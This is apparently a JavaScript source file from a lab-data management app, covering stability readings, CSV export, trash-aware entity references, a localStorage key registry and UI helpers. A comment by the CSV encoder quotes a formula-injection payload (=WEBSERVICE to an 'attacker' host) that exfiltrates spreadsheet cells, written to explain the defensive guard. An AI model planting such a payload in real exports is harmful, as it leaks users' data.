    const s = new Set((Array.isArray(p.readings) ? p.readings : []).map(r => r && r.batchUid).filter(Boolean));
    if (p.batchUid) s.add(p.batchUid);
    return s;
  };
  const srcB = batchesOf(src);
  const shareTo = missing.filter(a => {
    if (!srcB.size) return true;
    const armB = new Set();
    points.filter(p => ck(p) === a).forEach(p => batchesOf(p).forEach(b => armB.add(b)));
    return !armB.size || [...armB].some(b => srcB.has(b));
  });
  if (!shareTo.length) return points;
  const copies = shareTo.map(a => ({ ...src, cond: a, sharedT0: true, sharedFrom: ck(src) }));
  const noCond = points.filter(p => !ck(p));
  const dropNoCond = !ck(src) && shareTo.length === missing.length && noCond.every(p => dayOf(p) === t0Day);
  const kept = dropNoCond ? points.filter(p => ck(p)) : points.slice();
  return kept.concat(copies).sort((a, b) => dayOf(a).localeCompare(dayOf(b)) || String(a.cond || '').localeCompare(String(b.cond || '')));
}

// Newest report first: by test date (its entry day when undated), then the later entered. A test date has no time, so
// without the second step two reports of one day kept list order (Jun, 21 Dec: a sample's Latest test report opened the
// morning's retest, not the full test entered after it).
function flNewestTest(a, b) {
  const day = t => String((t && t.testDate) || '').slice(0, 10) || (t && t.createdAt ? flLocalDay(t.createdAt) : '');
  return day(b).localeCompare(day(a)) || String((b && b.createdAt) || '').localeCompare(String((a && a.createdAt) || ''));
}
// One day's stability readings, by the rule below. Each carries its report's id and entry time, and the spec it was judged on.
function flStabDayReadings(g) {
  const rep = new Map();
  g.forEach(r => { if (!rep.has(r.testId)) rep.set(r.testId, { createdAt: r.enteredAt, testDate: r.day }); });
  return flSameDayOneSpec(g, r => r.fullSpec, r => rep.get(r.testId));
}

// Same-day readings under different specs (Jun, 30 Nov: SAMP-0174 pH 8.4 on Cleaner QC and 8.6 on Floor Polish QC read
// 8.5 "Fail" on the first report's spec). One rule for every rollup that makes one point per test date (Test
// Performance, smart search / the assistant's results, MCP coverage): a day's readings average only when they share a
// spec; when two reports judged the parameter on different specs (different panels), the later report of that day
// stands, as a retest stands for what it repeats. Replicates in one report, or under one spec, still average.
// entries: that day's readings; specOf(e) / testOf(e) read each one's spec and report.
function flSameDayOneSpec(entries, specOf, testOf) {
  if (!Array.isArray(entries) || entries.length < 2) return entries;
  if (new Set(entries.map(testOf)).size < 2) return entries;
  const sk = e => { try { return JSON.stringify(specOf(e) || null); } catch (_) { return 'null'; } };
  if (new Set(entries.map(sk)).size < 2) return entries;
  const when = e => { const t = testOf(e); return String((t && (t.createdAt || t.testDate)) || ''); };
  const last = testOf(entries.slice().sort((a, b) => when(a).localeCompare(when(b)))[entries.length - 1]);
  return entries.filter(e => testOf(e) === last);
}
function _resultArms(tests) {
  const byArm = new Map();   // name \0 condKey -> { name, cond, m0, unit, days: Map(day -> [values]) }
  const wordy = new Map();   // name -> [{ m, t }] with a text reading, for arm.words
  (tests || []).forEach(t => {
    const day = t.testDate ? String(t.testDate).slice(0, 10)
              : (t.createdAt ? flLocalDay(t.createdAt) : '');
    (t.measurements || []).forEach(m => {
      const name = (m.parameter || '').trim();
      if (!name) return;
      const v = flMeasNum(m).value;   // never parseFloat(m.value): "12 points", "6B" (12v)
      if (!Number.isFinite(v)) { if (typeof flArmWords === 'function' && flMeasType(m) === 'categorical') wordy.set(name, null); return; }
      const cond = typeof flReadingCondKey === 'function' ? flReadingCondKey(m, t) : _resultCondKey(m);
      const key = name + '\u0000' + cond;
      let a = byArm.get(key);
      if (!a) { a = { name, cond, m0: m, t0: t, unit: m.unit || '', days: new Map() }; byArm.set(key, a); }
      if (!a.unit && m.unit) a.unit = m.unit;
      if (!a.days.has(day)) a.days.set(day, []);
      a.days.get(day).push({ v, t, m });
    });
  });
  wordy.forEach((_, name) => wordy.set(name, flArmWords((tests || []).flatMap(t => (t.measurements || []).filter(m => (m.parameter || '').trim() === name).map(m => ({ m, t }))))));
  const out = new Map();
  const _specOf = e => (typeof _resolveSpec === 'function' ? (_resolveSpec(e.m, e.t.templateId) || {}).spec : e.m.acceptanceCriteria) || null;
  byArm.forEach(a => {
    const points = [...a.days.entries()].sort((x, y) => x[0].localeCompare(y[0]))
      .map(([day, es]) => { const vs = flSameDayOneSpec(es, _specOf, e => e.t).map(e => e.v); return { day, value: vs.reduce((s, x) => s + x, 0) / vs.length, n: vs.length }; });
    const vals = points.map(p => p.value);
    const arm = {
      cond: a.cond, m0: a.m0, t0: a.t0, unit: a.unit, points,
      n: points.length,
      readings: points.reduce((s, p) => s + p.n, 0),
      latest: +points[points.length - 1].value.toFixed(6),
      mean: +(vals.reduce((s, x) => s + x, 0) / vals.length).toFixed(6),
      // Date means carry float dust (5.9 + 5.9 + 5.9) / 3 = 5.900000000000001,
      // which a query like `pH_min >= 5.9` would trip on.
      min: +Math.min(...vals).toFixed(6), max: +Math.max(...vals).toFixed(6),
    };
    // Its latest day holds words, not a number: { label, day } ("separated"), so `latest` is an older value.
    const w = wordy.has(a.name) && wordy.get(a.name).get(a.cond);
    if (w && w.last) arm.words = w;
    if (!out.has(a.name)) out.set(a.name, []);
    out.get(a.name).push(arm);
  });
  // Primary first — what a plain parameter name means (13n): the readings with
  // NO run condition when there are any, as the DOE Matrix, Coverage, Formula
  // Compare and MCP read it; otherwise the longest record, on a tie the arm
  // under the DECLARED default condition (flCondDefaultScore), then the most
  // recent, then by name so the order is stable across devices. It used to be
  // the longest record outright, so a formula with a 90-day storage study
  // answered `Viscosity` with its aged 25 °C value while the others answered
  // with their release value. The score is only worked out when there are two
  // arms to choose between — search runs this per keystroke.
  out.forEach(list => {
    if (list.length < 2) return;
    list.forEach(a => { a.isDefault = flCondDefaultScore(a.m0, a.t0); });
    list.sort((x, y) => ((x.cond ? 1 : 0) - (y.cond ? 1 : 0)) || (y.n - x.n) || (y.isDefault - x.isDefault)
      || y.points[y.points.length - 1].day.localeCompare(x.points[x.points.length - 1].day)
      || x.cond.localeCompare(y.cond));
  });
  return out;
}

// "Storage 25 °C / 60% RH" and "Storage 40 °C / 75% RH" share their key, so
// the tags drop it: a cell or a column header has room for "25 °C / 60% RH", not the sentence.
function flCondTags(conds) {
  const named = conds.filter(Boolean);
  let pre = '';
  if (named.length > 1) {
    const first = named[0];
    let i = 0;
    while (i < first.length && named.every(c => c[i] === first[i])) i++;
    pre = first.slice(0, i);
    pre = pre.slice(0, pre.lastIndexOf(' ') + 1);   // whole words only
  }
  const tags = conds.map(c => c ? (c.slice(pre.length) || c) : 'no condition');
  // …and then only as much as tells them apart: "25 °C / 60% RH" and
  // "40 °C / 75% RH" differ already in "25 °C" vs "40 °C". The full condition
  // stays in the tag's tooltip. Falls back to the whole text on any collision.
  const lead = tags.map(t => t.split(/\s+[\/·]\s+/)[0]);
  return (new Set(lead).size === lead.length) ? lead : tags;
}

// Is this reading taken under the DEFAULT run condition its Test Method or
// Test Panel declares? The tiebreak for which arm is "primary" when two arms
// have equally long records: the arm under the declared default (storage
// "25 °C / 60% RH" on a stability panel) is the method's ordinary test, the
// others are its variations. Before this, a tie fell to the condition NAME, so
// the ambient arm won only because "25 °C" sorts before "40 °C" — a lab with
// "5 °C" beside "25 °C" got the 25 °C arm. 1 when every declared default the
// reading has a value for matches (and there is at least one), else 0. Keys
// compare case-insensitively, like _condMatchKey.
function flCondDefaultScore(m, t) {
  const c = m && m.conditions;
  if (!c || typeof c !== 'object') return 0;
  const decls = [];
  try {
    if (typeof _trCondDefs === 'function') decls.push(..._trCondDefs(m));   // method's, or kept on the reading (35x)
    else { const method = (typeof _trMethodOf === 'function') ? _trMethodOf(m) : null; if (method && Array.isArray(method.conditions)) decls.push(...method.conditions); }
    const tmpl = (t && t.templateId && typeof db !== 'undefined' && db)
      ? ((typeof _trTemplateById === 'function') ? _trTemplateById(t.templateId) : (db.templates || []).find(x => x && x.id === t.templateId)) : null;   // in Trash / kept copy too (35z)
    if (tmpl && Array.isArray(tmpl.conditions)) decls.push(...tmpl.conditions);
  } catch (_) {}
  const lc = {};
  Object.keys(c).forEach(k => { lc[k.toLowerCase()] = c[k]; });
  let matched = 0;
  for (const d of decls) {
    if (!d || !d.key || d.default == null || d.default === '') continue;
    const v = lc[String(d.key).toLowerCase()];
    if (v == null || v === '') continue;
    if (String(v).trim() !== String(d.default).trim()) return 0;
    matched++;
  }
  return matched ? 1 : 0;
}

// Shared method-suggestions <datalist> for any editor's Method input (bound via
// `list="<id>"`). Method stays FREE TEXT — this only converges spellings
// (ASTM D412 vs ASTM-D412). Sources, deduped case-insensitively: curated common
// methods, library Test Methods' defaultMethod, panel methods, and methods
// already used in measurement history. Referenced at render time, so entities
// defined in later-loaded files (db, _TMPL_COMMON_METHODS) are available.
function methodDatalistHtml(id) {
  const acc = new Map();
  const add = m => { const s = (m == null ? '' : String(m)).trim(); if (s && !acc.has(s.toLowerCase())) acc.set(s.toLowerCase(), s); };
  try { if (typeof _TMPL_COMMON_METHODS !== 'undefined') _TMPL_COMMON_METHODS.forEach(add); } catch (_) {}
  try {
    if (typeof db !== 'undefined' && db) {
      (db.parameters || []).forEach(p => add(p.defaultMethod));
      (db.templates || []).forEach(t => (t.parameters || []).forEach(p => add(p.method)));
      (db.testResults || []).forEach(t => (t.measurements || []).forEach(m => add(m.method)));
    }
  } catch (_) {}
  const opts = [...acc.values()].sort((a, b) => a.localeCompare(b)).slice(0, 250)
    .map(v => `<option value="${esc(v)}"></option>`).join('');
  return `<datalist id="${esc(id)}">${opts}</datalist>`;
}

// ============================================================
// CSV cell encoder with formula-injection guard
// ------------------------------------------------------------
// Centralizes two concerns every CSV exporter has historically
// gotten partially right:
//
//   1. RFC 4180 escaping: any cell containing ", comma, CR or LF
//      gets wrapped in double-quotes with embedded " doubled.
//   2. Excel/LibreOffice/Sheets formula-injection guard: any cell
//      whose first character is =, +, -, @, \t, \r, \n is prefixed
//      with a single quote so the spreadsheet treats it as text
//      rather than a formula. Otherwise a formula named
//      `=WEBSERVICE("http://attacker/?d="&A1)` will exfiltrate
//      neighboring data the moment the CSV is opened. OWASP CSV
//      injection — caught 2026-05-31 by CSV stress test.
//
// Use `csvCell(value)` in every exporter instead of hand-rolled
// `s.replace(/"/g, '""')` patterns. The same helper handles
// numbers (toString'd), nulls (''), and strings safely.
// "Name (unit)" for headers — unless the name already carries that unit
// ("Viscosity (KU)" + KU must not become "Viscosity (KU) (KU)").
function withUnit(name, unit) {
  const n = String(name == null ? '' : name);
  const u = String(unit == null ? '' : unit).trim();
  if (!u) return n;
  return n.toLowerCase().includes('(' + u.toLowerCase() + ')') ? n : `${n} (${u})`;
}

function csvCell(v) {
  if (v == null) return '';
  let s = String(v);
  // A plain number (-3.88, +2, 1e-5) cannot be a formula, and prefixing it
  // turned every NEGATIVE value in every export into text ("'-3.88"). Only a
  // strict numeric literal is exempt: "-1+1" still gets the guard.
  if (/^[=+\-@\t\r\n]/.test(s) && !/^[+-]?(\d+\.?\d*|\.\d+)([eE][+-]?\d+)?$/.test(s)) s = "'" + s;
  return /[",\n\r]/.test(s) ? '"' + s.replace(/"/g, '""') + '"' : s;
}

// ============================================================
// Orphan-reference helpers
// ------------------------------------------------------------
// When a render encounters a reference to an entity by id (e.g. a
// batch.formulationId pointing to a formula that's been trashed,
// or a sample.batchId pointing to a deleted batch, or a composition
// row's ingredientId pointing to a deleted ingredient), we want a
// uniform "(deleted)" chip + tooltip — never a silent miss, never
// a crash, never a misleading "looks fine" render.
//
// Two states matter:
//   - 'trashed'  → entity is in db.trash and can be restored
//   - 'missing'  → entity is not in active nor trash (truly broken ref)
//
// `collection` is the singular field name: 'formulations', 'batches',
// 'samples', 'ingredients', 'testResults', 'templates', 'projects',
// 'equipment', 'parameters'. Matches both top-level db arrays and
// the `type` field on trash entries (trash uses singular: 'formulation',
// 'batch', 'sample', 'ingredient', 'testResult', etc.).
//
// resolveEntityRef returns { entity, state }:
//   { entity: <the obj>, state: 'active' | 'trashed' | 'missing' }
//
// entityRefHtml returns ready-to-inline HTML for the typical "show
// this entity's name + state" rendering. Pass `opts.format(e)` to
// override the label (e.g. show uid instead of name).
// ============================================================
const _COLLECTION_TO_TRASH_TYPE = {
  formulations: 'formulation',
  batches:      'batch',
  samples:      'sample',
  ingredients:  'ingredient',
  testResults:  'testResult',
  templates:    'template',
  projects:     'project',
  equipment:    'equipment',
  parameters:   'parameter',
  procedureTemplates: 'procedureTemplate',
};

// A cloud workspace keeps its Trash on the server and fetches it when the Trash view opens, so a page that names a
// trashed record before then (a test report's deleted batch) had nothing to name it from: "Deleted batch" (Jun, 2 Nov,
// TEST-0024). The first time a reference can't be found, fetch the Trash once per workspace in the background and
// redraw, unless a dialog is open or someone is typing (a redraw mustn't lose what they're doing).
let _flTrashAskedFor = null;
function _flFetchTrashOnce() {
  try {
    const pro = window.__pro, u = pro && pro.getCurrentUser && pro.getCurrentUser();
    if (!pro || typeof pro.refreshTrash !== 'function' || !u || !u.workspaceId || _flTrashAskedFor === u.workspaceId) return;
    _flTrashAskedFor = u.workspaceId;
    setTimeout(() => {
      pro.refreshTrash().then(() => {
        if (typeof db === 'undefined' || !db || !Array.isArray(db.trash) || !db.trash.length) return;
        const a = document.activeElement;
        if (document.querySelector('.modal-backdrop') || (a && /^(INPUT|TEXTAREA|SELECT)$/.test(a.tagName)) || (a && a.isContentEditable)) return;
        if (typeof navigate === 'function' && typeof currentView !== 'undefined') navigate(currentView, typeof _currentParams !== 'undefined' ? _currentParams : undefined, true);
      }).catch(() => {});
    }, 0);
  } catch (_) {}
}
function resolveEntityRef(collection, id) {
  if (!id) return { entity: null, state: 'missing' };
  const arr = (typeof db !== 'undefined' && Array.isArray(db[collection])) ? db[collection] : [];
  const active = arr.find(x => x && x.id === id);
  if (active) return { entity: active, state: 'active' };
  const trashType = _COLLECTION_TO_TRASH_TYPE[collection] || collection;
  const trashed = (typeof db !== 'undefined' && Array.isArray(db.trash))
    ? db.trash.find(t => t && t.type === trashType && t.item && t.item.id === id)
    : null;
  if (trashed) return { entity: trashed.item, state: 'trashed' };
  if (typeof _flFetchTrashOnce === 'function') _flFetchTrashOnce();   // a cloud workspace: its Trash may not be fetched yet
  return { entity: null, state: 'missing' };
}

function entityRefHtml(collection, id, opts) {
  opts = opts || {};
  const { entity, state } = resolveEntityRef(collection, id);
  const fmt = (e) => opts.format ? opts.format(e) : (e ? (e.name || e.uid || e.id) : (id || ''));
  // translate="no" on the NAME/id itself: a record's name is a user identifier;
  // browser page-translation should leave it as typed (the "⊘ deleted" / "?
  // missing" status chips ARE prose, so they stay translatable, outside the span).
  if (state === 'active') return `<span translate="no">${esc(fmt(entity))}</span>`;
  if (state === 'trashed') {
    return `<span class="orphan-ref orphan-trashed" title="Trashed; restore from Trash to reconnect, or edit to point elsewhere."><span translate="no">${esc(fmt(entity))}</span><span class="orphan-chip">⊘ deleted</span></span>`;
  }
  // missing — broken ref
  const labelMissing = opts.missingLabel || (id ? esc(id) : '—');
  return `<span class="orphan-ref orphan-missing" title="Reference is broken — entity not in active list nor trash. Edit to point elsewhere."><span translate="no">${labelMissing}</span><span class="orphan-chip">? missing</span></span>`;
}

// ---- localStorage key registry --------------------------------------
// One source of truth for every `formlab_*` localStorage key TTLab
// writes, so a future grep "where is X persisted" lands in exactly
// one file. Most legacy call sites still use string literals (each
// key is referenced in only one file, so the migration cost outweighs
// the typo-safety benefit). New code SHOULD prefer LS_KEYS, and code
// touched for other reasons should opportunistically switch over.
//
// Conventions:
//   - Prefix every key with `formlab_` so localStorage stays namespaced.
//   - Append `_v<n>` to any key whose shape might evolve incompatibly
//     (e.g. _sort_v1, _fx_v1) — bumping the suffix is how we retire a
//     stale shape without writing a migrator.
//   - Group by domain in the registry below; keep the literal value as
//     the human-readable key (no opaque codes).
//
// The lsKeysAll() helper enumerates every formlab_* key currently in
// localStorage — useful for a "Clear UI state" tool or debug dump.
const LS_KEYS = {
  // ---- Core app state ----
  db:                'formlab_db',                 // serialized DB JSON
  actor:             'formlab_actor',              // audit-log "who" stamp
  sidebarCollapsed:  'formlab_sidebar_collapsed',
  sidebarWidth:      'formlab_sidebar_width',
  navCollapsed:      'formlab_nav_collapsed',   // migrated 2026-05-28 from `formlab.navCollapsed`

  lastExport:        'formlab_last_export',        // ISO of last export

  // ---- Backup / storage hygiene ----
  backupSnooze:       'formlab_backup_snooze',     // ISO, snooze until
  storageNoticeSeen:  'formlab_storage_notice_seen',

  // ---- Recents & favorites ----
  favorites:          'formlab_favorites',
  recentItems:        'formlab_recent_items',
  recentIngredients:  'formlab_recent_ingredients',  // composition picker recents (added 2026-05-31)

  // ---- Costing ----
  displayCurrency: 'formlab_display_currency',
  fxV1:            'formlab_fx_v1',

  // ---- Integrations ----
  geminiKey: 'formlab_gemini_key',
  erpUrl:    'formlab_erp_url',

  // ---- Sort / dashboards ----
  sortV1:              'formlab_sort_v1',
  dashLayout:          'formlab_dash_layout',
  priceAlertThreshold: 'formlab_price_alert_threshold',

  // ---- Barcode / labels ----
  labelStyle: 'formlab_label_style',
  labelSize:  'formlab_label_size',

  // ---- DOE Matrix (assembler) ----
  asmPaste:           'formlab_asm_paste',
  asmGuideDismissed:  'formlab_asm_guide_dismissed',

  // ---- Per-list view state (one set per entity) ----
  ingViewMode:        'formlab_ing_view_mode',
  ingFilterV1:        'formlab_ing_filter_v1',
  ingGroupField:      'formlab_ing_group_field',
  ingGroupColSort:    'formlab_ing_group_col_sort',
  formViewMode:       'formlab_form_view_mode',
  formFilterV1:       'formlab_form_filter_v1',
  formGroupField:     'formlab_form_group_field',
  formGroupColSort:   'formlab_form_group_col_sort',
  batchViewMode:      'formlab_batch_view_mode',
  batchFilterV1:      'formlab_batch_filter_v1',
  batchGroupField:    'formlab_batch_group_field',
  batchGroupColSort:  'formlab_batch_group_col_sort',
  batchPerfIncludeDesc: 'formlab_batch_perf_include_desc',
  sampleViewMode:     'formlab_sample_view_mode',
  sampleGroupField:   'formlab_sample_group_field',
  sampleGroupColSort: 'formlab_sample_group_col_sort',
  testViewMode:       'formlab_test_view_mode',
  testFilterV1:       'formlab_test_filter_v1',
  testGroupField:     'formlab_test_group_field',
  testGroupColSort:   'formlab_test_group_col_sort',
  projViewMode:       'formlab_proj_view_mode',
  projFilterV1:       'formlab_proj_filter_v1',
  projGroupField:     'formlab_proj_group_field',
  projGroupColSort:   'formlab_proj_group_col_sort',
  projLayout:         'formlab_proj_layout',
  projectsLayout:     'formlab_projects_layout',   // Projects list panels (proj* = Project page)
  tmplViewMode:       'formlab_tmpl_view_mode',
  tmplFilters:        'formlab_tmpl_filters',
  tmplDescriptorOpen: 'formlab_tmpl_descriptor_open',
  ptmplViewMode:      'formlab_ptmpl_view_mode',
  ptmplFilters:       'formlab_ptmpl_filters',
  ptmplDescriptorOpen:'formlab_ptmpl_descriptor_open',
  equipViewMode:      'formlab_equip_view_mode',
  equipDescriptorOpen:'formlab_equip_descriptor_open',
  paramViewMode:      'formlab_param_view_mode',
  paramDescriptorOpen:'formlab_param_descriptor_open',

  // ---- Test results entry ----
  trSessionDefaultsV1: 'formlab_tr_session_defaults_v1',
  testPastePrefs:      'formlab_test_paste_prefs',

  // ---- Inventory ----
  stockMovementsCollapsed:       'formlab_stock_movements_collapsed',

  // ---- Test compare / dashboard / drift ----
  compareFilters:                'formlab_compare_filters',
  testCompareControlsCollapsed:  'formlab_test_compare_controls_collapsed',
  testCompareInsightsCollapsed:  'formlab_test_compare_insights_collapsed',
  testComparePickerCollapsed:    'formlab_test_compare_picker_collapsed',
  testComparePickerWidth:        'formlab_test_compare_picker_width',
  testComparePickerWidths:       'formlab_test_compare_picker_widths',
  testCompareTableCollapsed:     'formlab_test_compare_table_collapsed',
  testCompareVizState:           'formlab_test_compare_viz_state',
  testDark:                      'formlab_test_dark',   // retired 2026-10-09: the app-wide colour mode replaced it
  testDashboardCollapsed:        'formlab_test_dashboard_collapsed',
  testDashboardPeriod:           'formlab_test_dashboard_period',
  driftHighlightsCollapsed:      'formlab_drift_highlights_collapsed',
  tcVizScopeHintDismissed:       'formlab_tc_viz_scope_hint_dismissed',

  // ---- Formulation analyze (Find by Results / compare) ----
  faIngValMode:        'formlab_fa_ing_val_mode',
  faLastCompareIds:    'formlab_fa_last_compare_ids',
  faPillsCollapsed:    'formlab_fa_pills_collapsed',

  // ---- Viz engine / stability ----
  // The viz engine builds per-adapter keys at runtime as
  // `formlab_viz_<stateKey>` (see js/viz/engine.js) — keep the prefix
  // listed so lsKeysAll() callers know to expect the family, even though
  // no concrete value lives at the bare prefix.
  colorMode:     'formlab_color_mode',   // Light / Dark / Match system, per device (flColorMode)
  darkTint:      'formlab_dark_tint',    // Dark color: Black (default) / Blue, per device (flDarkTint)
  vizPrefix:     'formlab_viz_',
  vizColorblind: 'formlab_viz_colorblind',
  vizCompare:    'formlab_viz_compare',
  compScale:     'formlab_comp_scale',
  stabilityState:'formlab_stability_state',

  // ---- IndexedDB attachments store name (not actually localStorage,
  //      but kept here so the namespace audit catches it). ----
  attachmentsStoreName: 'formlab_attachments',
};

// Safe wrappers — every localStorage access in TTLab should tolerate
// disabled storage (Safari private mode, quota exhaustion, etc.) without
// crashing the page. Use these instead of bare try/catch around
// localStorage.* at new call sites.
function lsGet(key, fallback)  { try { const v = localStorage.getItem(key); return v == null ? (fallback ?? null) : v; } catch (_) { return fallback ?? null; } }
function lsSet(key, value)     { try { localStorage.setItem(key, value); return true; } catch (_) { return false; } }
function lsRemove(key)         { try { localStorage.removeItem(key); return true; } catch (_) { return false; } }
function lsGetJSON(key, fallback) { try { const v = localStorage.getItem(key); return v == null ? fallback : JSON.parse(v); } catch (_) { return fallback; } }
function lsSetJSON(key, value) { try { localStorage.setItem(key, JSON.stringify(value)); return true; } catch (_) { return false; } }

// Enumerate every formlab_* key currently in localStorage. Useful for a
// "Clear UI state" tool, debug dumps, or migration scripts. Returns []
// when storage is disabled.
function lsKeysAll() {
  try {
    const out = [];
    for (let i = 0; i < localStorage.length; i++) {
      const k = localStorage.key(i);
      if (k && k.startsWith('formlab_')) out.push(k);
    }
    return out.sort();
  } catch (_) { return []; }
}

// Reusable "blue info panel with collapsible body" used by list-page
// intros (Step Presets, Test Panels — both have a multi-sentence
// orientation paragraph that's useful once but takes up space forever
// otherwise). Uses native <details>/<summary> so keyboard + a11y
// support comes for free; the default disclosure marker is hidden via
// CSS and replaced with a ▾/▸ on the right edge of the summary line.
//
// Args:
//   storageKey — localStorage key for the open/closed bit (e.g.
//                'formlab_ptmpl_descriptor_open'). Persists per-page.
//                Defaults to open on first visit.
//   icon       — left-side glyph (e.g. '⊟', '≣'). Plain text or HTML.
//   title      — bold lead text shown both collapsed and expanded.
// ── View info popover (ⓘ button in topbar) ─────────────────────────────────
// Lightweight alternative to the descriptor panel. Call showInfoPopover(btn)
// from a topbar button; the popover appears below it and closes on any outside
// click or Esc. Set _viewInfoHtml before rendering the topbar.
let _viewInfoHtml = '';
// An About ⓘ that opens a short key (one mark or term per line) in the shared info popover (Dan, 12 Dec).
// rows: [[term, meaning], …]; term may be HTML (a coloured mark). marks: every term is a small drawn mark, so the
// first column is only as wide as one.
function flInfoKeyBtnHtml(label, rows, head, marks) {
  const html = `<div class="ta-key${marks ? ' ta-key-marks' : ''}">${head ? `<div class="ta-key-head">${head}</div>` : ''}${rows.map(([t, m]) => `<div><span class="fl-key-t">${t}</span>${m}</div>`).join('')}</div>`;
  return `<button type="button" class="btn btn-info-subtle" data-no-report aria-label="${label}" onclick="event.stopPropagation(); _viewInfoHtml = this.nextElementSibling.innerHTML; showInfoPopover(this)"><span class="fl-info" aria-hidden="true"></span></button><template>${html}</template>`;
}
function showInfoPopover(btn) {
  const existing = document.getElementById('view-info-popover');
  if (existing) { _closeInfoPopover(); return; }
  const pop = document.createElement('div');
  pop.id = 'view-info-popover';
  pop.className = 'view-info-popover';
  pop.innerHTML = _viewInfoHtml;
  document.body.appendChild(pop);
  const rect = btn.getBoundingClientRect();
  pop.style.top = (rect.bottom + 6) + 'px';
  const right = window.innerWidth - rect.right;
  pop.style.right = Math.max(right, 8) + 'px';
  pop.style.maxWidth = Math.min(440, window.innerWidth - 24) + 'px';
  setTimeout(() => {
    document.addEventListener('click', _closeInfoPopoverOnClick);
    document.addEventListener('keydown', _closeInfoPopoverOnEsc);
  }, 0);
}
// Every way it closes takes both listeners off (10 Dec: Dan, "(i) buttons dont show a second time"). An outside
// press closes it through flCloseAllPopups and that click is used up, so a { once } click listener stayed armed
// and shut the NEXT popover the moment its own button opened it.
function _closeInfoPopoverOnClick(e) {
  if (e && e.target && e.target.closest && e.target.closest('#view-info-popover')) return;   // reading or selecting inside it
  _closeInfoPopover();
}
function _closeInfoPopover() {
  document.getElementById('view-info-popover')?.remove();
  document.removeEventListener('click', _closeInfoPopoverOnClick);
  document.removeEventListener('keydown', _closeInfoPopoverOnEsc);
}
function _closeInfoPopoverOnEsc(e) { if (e.key === 'Escape') _closeInfoPopover(); }

//   body       — HTML body shown only when expanded. May contain <em>,
//                <strong>, <a>, etc. — escape user-supplied parts.
function collapsibleDescriptorHtml({ storageKey, icon, title, body }) {
  let open = true;
  try { if (localStorage.getItem(storageKey) === '0') open = false; } catch {}
  // Use a plain <div> instead of <details>/<summary> to avoid cross-browser
  // width-inheritance bugs inside flex columns (some engines don't constrain
  // the anonymous <details> content box, causing text to render unconstrained
  // and then get clipped by overflow:hidden).
  return `<div class="descriptor-panel${open ? ' open' : ''}" data-storage-key="${esc(storageKey)}">
    <div class="descriptor-panel-summary" role="button" tabindex="0" aria-expanded="${open}" onclick="_onDescriptorToggle(this.closest('.descriptor-panel'))" onkeydown="if(event.key==='Enter'||event.key===' '){event.preventDefault();_onDescriptorToggle(this.closest('.descriptor-panel'))}">
      <span class="descriptor-panel-icon" aria-hidden="true">${icon}</span>
      <strong class="descriptor-panel-title">${title}</strong>
      <span class="descriptor-panel-chev" aria-hidden="true">${open ? '<span class="fl-tri fl-tri-down"></span>' : '<span class="fl-tri fl-tri-right"></span>'}</span>
    </div>
    <div class="descriptor-panel-body"${open ? '' : ' hidden'}>${body}</div>
  </div>`;
}

// Toggle the descriptor panel open/closed. Works on the outer .descriptor-panel div.
function _onDescriptorToggle(el) {
  const key = el.dataset.storageKey;
  const nowOpen = !el.classList.contains('open');
  el.classList.toggle('open', nowOpen);
  const bodyEl = el.querySelector('.descriptor-panel-body');
  if (bodyEl) bodyEl.hidden = !nowOpen;
  const summaryEl = el.querySelector('.descriptor-panel-summary');
  if (summaryEl) summaryEl.setAttribute('aria-expanded', String(nowOpen));
  if (key) {
    try { localStorage.setItem(key, nowOpen ? '1' : '0'); } catch {}
  }
  const chev = el.querySelector('.descriptor-panel-chev');
  if (chev) chev.innerHTML = nowOpen ? '<span class="fl-tri fl-tri-down"></span>' : '<span class="fl-tri fl-tri-right"></span>';
}

function v(id) { const el = document.getElementById(id); return el ? el.value : ''; }
function nv(id) { const el = document.getElementById(id); if (!el || el.value === '') return null; return parseFloat(el.value); }
// The local day of a stored time (28 Nov: it cut the UTC string, so "Updated", a version's "Saved", Trash and
// cost dates read tomorrow in the evening). A plain YYYY-MM-DD stays as written.
function shortDate(iso) { if (!iso) return '—'; return (typeof flLocalDay === 'function' && flLocalDay(iso)) || String(iso).slice(0, 10); }

// ── New-record flash ────────────────────────────────────────────────────────
// After a record is added, briefly scroll its list row into view and flash it so
// the user sees where it landed (a long, sorted list can drop a new row off-screen
// with no cue). Called from the create* functions in db.js, so it covers every
// add path (modal, inline, duplicate, AI) in one place. List rows + cards already
// carry data-row-id="<id>", so the same selector hits table and card views.
//
// Self-deferring: the create handler renders the list right AFTER create* returns,
// so we wait a frame (with a few retries) for the row to exist. A cancellation
// token means a bulk burst (CSV import, demo load) only flashes its LAST row, not
// every one — and if the view navigated away (no matching row), it just gives up.
// Yellow "here it is" flash on an EXISTING element — scrolls it into view, then
// fades a highlight. Distinct from flashNewRow's blue create-flash below: this
// marks a row you're being RETURNED to (coming back from a drill-down, or after
// a duplicate), where the row was already there and you just need to re-find it
// in a long table. Same treatment the duplicate flows use inline today.
function flFlashRow(el, ms) {
  if (!el) return;
  try { el.scrollIntoView({ behavior: 'smooth', block: 'center' }); }
  catch (_) { try { el.scrollIntoView(); } catch (__) {} }
  flPaintRowFlash(el, FL_RETURN_FLASH, 'background-color 0.6s', ms || 1600);
}
// Paint a highlight on a row AND on its pinned cells. A frozen first column
// (columns.js _renderFrozenCols) and the selection-checkbox column are sticky
// cells with their own opaque background, so a colour set on the <tr> alone
// shows everywhere EXCEPT the first column(s). Inline styles on those cells win
// over the freeze stylesheet; cleared together with the row.
// "Here it is" amber. Strong enough to read on every surface a returned-to
// element can sit on: white, the banded-row grey, the pale-amber diff rows and
// the tinted Needs Attention rows (#fef3c7 vanished on those).
const FL_RETURN_FLASH = '#fde68a';
// Dark: the pale amber was the brightest thing on the screen and washed out the row's light
// text (Jun, 22h). A deep amber reads as the same "here it is" on the dark rows and cards.
const FL_RETURN_FLASH_DARK = '#6b4f0c';
// Re-entrant: a second flash on an element that is still flashing (the Back
// return flash and the "show your picks" flash landing on the same card) used
// to save the FIRST flash's yellow as the element's "original" colour and put
// that back — so the yellow and the amber ring stayed on for good (Jun,
// 2026-09-25). The true originals now live in a WeakMap for as long as a flash
// is running; a repeat restarts the timers instead of re-saving.
const _flFlashState = new WeakMap();
function flPaintRowFlash(el, color, transition, ms) {
  if (!el) return;
  if (typeof FL_RETURN_FLASH_DARK !== 'undefined' && color === FL_RETURN_FLASH && typeof flIsDarkTheme === 'function' && flIsDarkTheme()) color = FL_RETURN_FLASH_DARK;
  const isRow = el.tagName === 'TR';
  // A colour on the <tr> alone is hidden by ANY cell with its own background —
  // pinned columns, banded or diff-tinted cells, inline cell styles — so paint
  // every direct cell. Each target's own inline background is saved and put
  // back afterwards (clearing to '' used to wipe a cell's designed tint).
